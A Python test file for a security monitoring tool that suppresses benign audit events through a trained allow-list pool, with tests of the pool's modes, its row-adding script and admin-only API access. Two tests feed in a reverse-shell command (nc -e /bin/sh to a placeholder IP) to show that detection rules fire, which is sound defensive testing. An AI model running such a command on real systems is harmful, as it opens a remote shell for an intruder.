"""The Trained Telemetry Pool (watchpost/trained_pool.py) and the script that adds its rows (scripts/ttp_add.py)."""

import importlib.util
import json
import unittest
from pathlib import Path
from unittest import mock

from tests.helpers import ServerTestCase
from tests.test_process_learning import Base, audit_event
from watchpost import process_learning, runtime_rules, trained_pool
from watchpost.normalize import parse_payload

# Loaded by path: a `scripts` package elsewhere on the machine would hide the repo's folder.
_spec = importlib.util.spec_from_file_location(
    "ttp_add", Path(__file__).resolve().parent.parent / "scripts" / "ttp_add.py")
ttp_add = importlib.util.module_from_spec(_spec)
_spec.loader.exec_module(ttp_add)

QUERY = ("dpkg-query", "-s", "ufw")
DPKG = "/usr/bin/dpkg-query"


def run(args=QUERY, exe=DPKG, **kwargs):
    return audit_event(args, exe, subj="unconfined", **kwargs)


class PoolTests(Base):
    def mode(self, mode, **more):
        trained_pool.save_settings(self.conn, "admin", {"mode": mode, **more})

    def counted(self, mode):
        return self.conn.execute("SELECT COALESCE(SUM(matched), 0) FROM trained_pool_stats WHERE mode = ?",
                                 (mode,)).fetchone()[0]

    def test_off_by_default_stores_everything(self):
        result = self.send(run())
        self.assertNotIn("suppressed", result)
        self.assertEqual((self.stored(), self.counted("shadow"), self.counted("on")), (1, 0, 0))

    def test_shadow_counts_and_stores(self):
        self.mode("shadow")
        result = self.send(run(), run())
        self.assertNotIn("suppressed", result)
        self.assertEqual((self.stored(), self.counted("shadow"), self.counted("on")), (2, 2, 0))

    def test_on_drops_and_counts_without_learning_or_exceptions(self):
        self.mode("on")
        result = self.send(run(), run())
        self.assertEqual(result["suppressed"], 2)
        self.assertEqual((self.stored(), self.counted("on")), (0, 2))
        overview = trained_pool.overview(self.conn)
        self.assertEqual(overview["totals"], {"would_drop": 0, "dropped": 2})
        self.assertEqual([(h["host"], h["matched"]) for h in overview["hosts"]], [("web01", 2)])

    def test_a_number_may_differ_where_the_rule_says_so(self):
        self.mode("on")
        self.send(run(("dirname", "/snap/firmware-updater/999/gpu-2404/bin/gpu-2404-provider-wrapper"),
                      "/usr/bin/dirname"))
        self.assertEqual(self.stored(), 0)

    def test_anything_unclear_is_stored(self):
        self.mode("on")
        kept = [
            run((*QUERY, "--extra")),
            run(("dpkg-query", "-s", "openssh-server")),
            run(exe="/usr/local/bin/dpkg-query"),
            run(exe="/tmp/dpkg-query"),
            run(tty="pts0"),
            run(success="no", exit_code=1),
            run(owner=1000),
            run(key="wp_identity"),
        ]
        for event in kept:
            self.send(event)
        self.assertEqual((self.stored(), self.counted("on")), (len(kept), 0))

    def test_a_switched_off_category_or_rule_is_stored(self):
        rule = trained_pool.load().match(DPKG, QUERY)
        self.mode("on", off_categories=[rule["category"]])
        self.send(run())
        self.mode("on", off_categories=[], off_rules=[rule["id"]])
        self.send(run())
        self.assertEqual(self.stored(), 2)

    def test_an_enabled_runtime_rule_keeps_what_it_matches(self):
        runtime_rules.set_enabled(self.conn, "admin", True)
        self.mode("on")
        rule_id = next(iter(self.conn.execute("SELECT id FROM rules WHERE enabled = 1 AND id LIKE 'runtime%'")))[0]
        with mock.patch.object(runtime_rules, "explain", lambda i, event, params: ([], None if i == rule_id else "no")):
            self.send(run())
        self.assertEqual(self.stored(), 1)

    def test_the_runtime_matchers_read_a_parsed_event(self):
        runtime_rules.set_enabled(self.conn, "admin", True)
        matchers = process_learning._runtime_matchers(self.conn)
        parsed = parse_payload("\n".join(run(("nc", "-e", "/bin/sh", "203.0.113.9", "4444"), "/usr/bin/nc")),
                               "auditd", "web01-audit")[0][0]
        self.assertIsNotNone(process_learning._rule_matching(matchers, parsed))

    def test_a_pool_file_that_is_not_valid_keeps_everything(self):
        bad = Path(self.dir) / "pool.json"
        bad.write_text('{"version": 1, "categories": {}, "rules": [{"id": "x"}]}', encoding="utf-8")
        self.mode("on")
        with mock.patch.object(trained_pool, "PATH", bad):
            self.send(run())
            self.assertIn("pool.json", trained_pool.overview(self.conn)["error"])
        self.assertEqual(self.stored(), 1)

    def test_switching_the_pool_off_leaves_local_exceptions(self):
        self.learn(audit_event())
        self.approve()
        self.mode("off")
        before = self.stored()
        self.send(audit_event(), run())
        self.assertEqual(self.stored(), before + 1)

    def test_preview_reads_stored_events_and_changes_nothing(self):
        self.send(run(), run(("id",), "/usr/bin/id"))
        preview = process_learning.trained_preview(self.conn)
        self.assertEqual((preview["scanned"], preview["matched"], preview["hosts"]), (2, 1, {"web01": 1}))
        self.assertEqual(self.stored(), 2)

    def test_settings_refuse_bad_values(self):
        for bad in ({"mode": "yes"}, {"extra": 1}, {"off_rules": "x"}, []):
            with self.assertRaises(ValueError):
                trained_pool.save_settings(self.conn, "admin", bad)


class ShippedRuleTests(Base):
    def test_the_shipped_file_is_valid_and_keeps_to_the_advice(self):
        data = json.loads(trained_pool.PATH.read_text(encoding="utf-8"))
        self.assertEqual(trained_pool.problems(data), [])
        added, left_out = ttp_add.add({"version": 0, "categories": {}, "rules": []},
                                      [(r["exe"], r["args"]) for r in data["rules"]], exact=True)
        self.assertEqual(left_out, [])
        self.assertEqual(len(added), len(data["rules"]))

    def test_no_shipped_command_raises_an_alert(self):
        """Every row, replayed with the built-in and host runtime rules on. A row that alerts does not belong."""
        runtime_rules.set_enabled(self.conn, "admin", True)
        events = []
        for rule in trained_pool.load().rules:
            exe = rule["exe"].replace("<n>", "7")
            args = [a.replace("<n>", "7").replace('"', "'").replace("\n", " ") for a in rule["args"]]
            events.append(run(args, exe, cwd="/var/ossec"))
        self.send(*events)
        titles = sorted({f"{r['rule_id']}: {r['title']}" for r in self.conn.execute("SELECT * FROM alerts")})
        self.assertEqual(titles, [])
        # Proves the replay can alert at all.
        self.send(run(("nc", "-e", "/bin/sh", "203.0.113.9", "4444"), "/usr/bin/nc", cwd="/var/ossec"))
        self.assertGreater(self.conn.execute("SELECT COUNT(*) FROM alerts").fetchone()[0], 0)


class AddRowTests(unittest.TestCase):
    def test_lines_are_read_in_both_forms(self):
        self.assertEqual(ttp_add.read_line("dpkg-query -s ufw \u00e2\u20ac\u201d entry 60; AI 100%"),
                         (None, "dpkg-query -s ufw"))
        self.assertEqual(ttp_add.read_line("x exe=/usr/bin/dpkg-query cmd=dpkg-query -s ufw key=wp_exec"),
                         ("/usr/bin/dpkg-query", "dpkg-query -s ufw"))
        self.assertIsNone(ttp_add.read_line("  "))

    def test_resolving_guesses_nothing(self):
        known = {"dpkg-query -s ufw": {(DPKG, QUERY)}}
        self.assertEqual(ttp_add.resolve(None, "dpkg-query -s ufw", known), [(DPKG, QUERY)])
        self.assertEqual(ttp_add.resolve(None, "dpkg-query -s nginx", known), [])
        self.assertEqual(ttp_add.resolve(DPKG, 'grep "a b"', known), [])

    def test_adding_numbers_generalises_and_skips(self):
        data = {"version": 0, "categories": {}, "rules": []}
        commands = [(DPKG, QUERY), (DPKG, QUERY), ("/usr/bin/grep", ["grep", "[^0-9]631 "]),
                    ("/usr/bin/grep", ["grep", "[^0-9]22 "]), ("/usr/bin/bash", ["bash", "-c", "true"]),
                    ("/usr/sbin/ipset", ["ipset", "list"])]
        added, left_out = ttp_add.add(data, commands, skip={"ipset"})
        self.assertEqual([(r["id"], r["args"][-1]) for r in added],
                         [("WP-TTP-0001", "ufw"), ("WP-TTP-0002", "[^0-9]<n> ")])
        self.assertEqual(len(left_out), 2)
        self.assertEqual(data["version"], 1)
        self.assertEqual(json.loads(ttp_add.dump(data)), data)


class ApiTests(ServerTestCase):
    def test_only_an_admin_reads_and_changes_the_pool(self):
        admin, analyst = self.client("admin"), self.client("analyst")
        status, body = admin.get("/api/trained-pool")[:2]
        self.assertEqual((status, body["settings"]["mode"]), (200, "off"))
        self.assertGreater(len(body["rules"]), 200)
        self.assertEqual(analyst.get("/api/trained-pool")[0], 403)
        self.assertEqual(analyst.post("/api/trained-pool", {"mode": "on"})[0], 403)
        self.assertEqual(admin.post("/api/trained-pool", {"mode": "nope"})[0], 400)
        self.assertEqual(admin.post("/api/trained-pool", {"mode": "shadow"})[1]["mode"], "shadow")
        self.assertEqual(admin.get("/api/trained-pool/preview")[1]["matched"], 0)


if __name__ == "__main__":
    unittest.main()
